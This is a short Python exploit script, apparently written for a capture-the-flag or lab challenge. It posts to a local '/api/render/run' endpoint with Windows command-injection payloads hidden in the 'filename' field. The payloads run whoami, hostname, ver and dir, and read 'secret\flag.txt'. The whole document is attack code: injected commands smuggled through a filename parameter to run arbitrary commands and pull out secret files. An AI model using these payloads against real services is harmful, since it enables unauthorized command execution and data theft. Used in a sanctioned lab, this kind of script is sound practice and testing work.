import json, urllib.request

BASE = "http://127.0.0.1:8890"

def post(path, obj):
    req = urllib.request.Request(BASE + path, data=json.dumps(obj).encode(),
                                 method="POST", headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=20) as r:
        return r.status, r.read().decode("utf-8", "replace")

for name, fn in [
    ("whoami",   'nul" & whoami & "'),
    ("hostname", 'nul" & hostname & ver & "'),
    ("flag",     'nul" & type secret\\flag.txt & "'),
    ("dir",      'nul" & dir secret & "'),
]:
    st, body = post("/api/render/run", {"filename": fn})
    print("=== %s -> %s" % (name, st))
    print(body[:1500])
